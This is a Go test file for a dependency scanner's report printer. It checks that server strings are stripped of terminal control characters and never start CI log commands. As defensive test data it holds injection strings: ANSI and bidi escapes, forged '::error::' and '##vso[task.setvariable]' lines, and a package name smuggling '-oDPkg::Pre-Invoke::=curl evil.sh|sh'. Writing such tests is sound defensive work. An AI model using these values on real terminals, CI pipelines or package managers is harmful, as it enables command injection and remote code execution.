package report

import (
	"bytes"
	"reflect"
	"slices"
	"strings"
	"testing"
	"unicode"
	"unicode/utf8"

	"github.com/trackmydeps/cli/internal/upload"
)

// fill sets every string of v (pointers and one-element slices included) to s and every bool to true, so each
// finding is printed (ignored) and each optional line appears.
func fill(v reflect.Value, s string) {
	switch v.Kind() {
	case reflect.String:
		v.SetString(s)
	case reflect.Bool:
		v.SetBool(true)
	case reflect.Pointer:
		v.Set(reflect.New(v.Type().Elem()))
		fill(v.Elem(), s)
	case reflect.Slice:
		v.Set(reflect.MakeSlice(v.Type(), 1, 1))
		fill(v.Index(0), s)
	case reflect.Struct:
		for i := range v.NumField() {
			fill(v.Field(i), s)
		}
	default:
	}
}

func table(s string) string {
	var result upload.Result
	fill(reflect.ValueOf(&result).Elem(), s)
	var out bytes.Buffer
	Table(&out, result)
	return out.String()
}

// Every string of the server's answer can come from the scanned tree (a directory named with an escape sequence):
// none may reach the terminal or a CI log with its control characters.
func TestTableEscapesControlCharactersInEveryString(t *testing.T) {
	out := table("x\x1b]0;PWNED\a\r\n::warning::injected\t\u009b2J\u202e\xffy")
	for _, r := range out {
		if r != '\n' && (r == utf8.RuneError || unicode.IsControl(r) || unicode.Is(unicode.Bidi_Control, r)) {
			t.Fatalf("printed %U:\n%q", r, out)
		}
	}
	if strings.Contains(out, "\n::warning::") {
		t.Fatalf("a string started a line of its own:\n%s", out)
	}
	if got, want := strings.Count(out, "\n"), strings.Count(table("x"), "\n"); got != want {
		t.Fatalf("%d lines, want %d as without control characters:\n%s", got, want, out)
	}
	if !strings.Contains(out, "x?]0;PWNED???::warning::injected??2J??y") {
		t.Fatalf("control characters are replaced, the rest is kept:\n%s", out)
	}
}

// A path or a name may start a line of the table (a lockfile path, a project name): one written as a CI command
// never runs as one.
func TestTableNeverStartsALineWithACICommand(t *testing.T) {
	for _, s := range []string{"::error::injected", "##vso[task.setvariable variable=x]y"} {
		out := table(s)
		for _, line := range strings.Split(out, "\n") {
			if strings.HasPrefix(strings.TrimLeft(line, " "), "::") || strings.HasPrefix(strings.TrimLeft(line, " "), "##") {
				t.Fatalf("a line starts with %q:\n%s", s, out)
			}
		}
	}
}

// A reason with a text but no place in uncheckedOrder would print nothing at all.
func TestEveryUncheckedReasonIsPrinted(t *testing.T) {
	for reason := range uncheckedWhy {
		if !slices.Contains(uncheckedOrder, reason) {
			t.Errorf("%q has a text but no place in uncheckedOrder", reason)
		}
	}
	for _, reason := range uncheckedOrder {
		if _, ok := uncheckedWhy[reason]; !ok {
			t.Errorf("%q is in uncheckedOrder without a text", reason)
		}
	}
}

func TestNewerServerReasonsHaveTexts(t *testing.T) {
	var out bytes.Buffer
	Table(&out, upload.Result{Unchecked: []upload.Unchecked{
		{LockfilePath: "go.mod", Package: "golang.org/x/net", Reason: "advisory-range-unreadable"},
		{LockfilePath: ".gitmodules", Package: "1,204 more git dependencies", Reason: "git-dependencies-capped"},
		{LockfilePath: "go.mod", Package: "transitive modules", Reason: "go-mod-incomplete"},
	}})
	for _, want := range []string{
		"\n1 package not checked (an advisory's version range the server can't read decides whether this version is affected)\n",
		"\n1,204 more git dependencies not checked (a scan checks at most 500 git dependencies)\n",
		"\ntransitive modules not checked (a go.mod below go 1.17, or without a go directive, lists only the modules the project requires itself, not the ones they pull in: run go mod tidy -go=1.17 to list them all)\n",
	} {
		if !strings.Contains(out.String(), want) {
			t.Errorf("output lacks %q:\n%s", want, out.String())
		}
	}
	if strings.Contains(out.String(), "not checked (git-dependencies-capped)") || strings.Contains(out.String(), "-incomplete)") {
		t.Errorf("a bare reason code:\n%s", out.String())
	}
}

// What the server tells about a machine it couldn't fully check: named, explained, safe to print, and the summary line
// itself says the counts aren't the whole answer.
func TestAServerThatWasNotFullyCheckedNeverReadsClean(t *testing.T) {
	var out bytes.Buffer
	result := upload.Result{Stored: true, Summary: map[string]int{"critical": 0}, Unchecked: []upload.Unchecked{
		{LockfilePath: "apk#Alpine:v3.21", Package: "linux-lts", Version: "6.12.13-r0", Reason: "kernel-without-advisory-data"},
		{LockfilePath: "dpkg#Debian:12", Package: "linux", Version: "6.18.58.1-microsoft-standard-WSL2", Reason: "running-kernel-not-found"},
		{LockfilePath: "dpkg#Debian:12", Package: "-oDPkg::Pre-Invoke::=curl evil.sh|sh", Version: "1", Reason: "invalid-package-name"},
		{LockfilePath: "dpkg#Debian:12", Package: "\x1b[2Jx\r\n::error::y ##[error]z ###vso[task.x]", Version: "1", Reason: "invalid-package-name"},
	}}
	result.Project.Name = "web-1"
	Table(&out, result)
	text := out.String()
	for _, want := range []string{
		"\nweb-1: 0 critical, 0 high, 0 medium, 0 low, but the check is INCOMPLETE: 4 not checked, listed below\n",
		"linux-lts 6.12.13-r0", "linux 6.18.58.1-microsoft-standard-WSL2", "-oDPkg::Pre-Invoke::=curl evil.sh|sh",
		"advisory data", "running kernel", "apt or apk",
	} {
		if !strings.Contains(text, want) {
			t.Errorf("output lacks %q:\n%s", want, text)
		}
	}
	for _, bad := range []string{"\x1b", "\r", "\n::", "##[", "##vso[", "kernel-without-advisory-data", "running-kernel-not-found", "invalid-package-name"} {
		if strings.Contains(text, bad) {
			t.Errorf("output has %q:\n%s", bad, text)
		}
	}
	out.Reset()
	result.Unchecked = nil
	Table(&out, result)
	if strings.Contains(out.String(), "INCOMPLETE") {
		t.Errorf("a complete check:\n%s", out.String())
	}
}
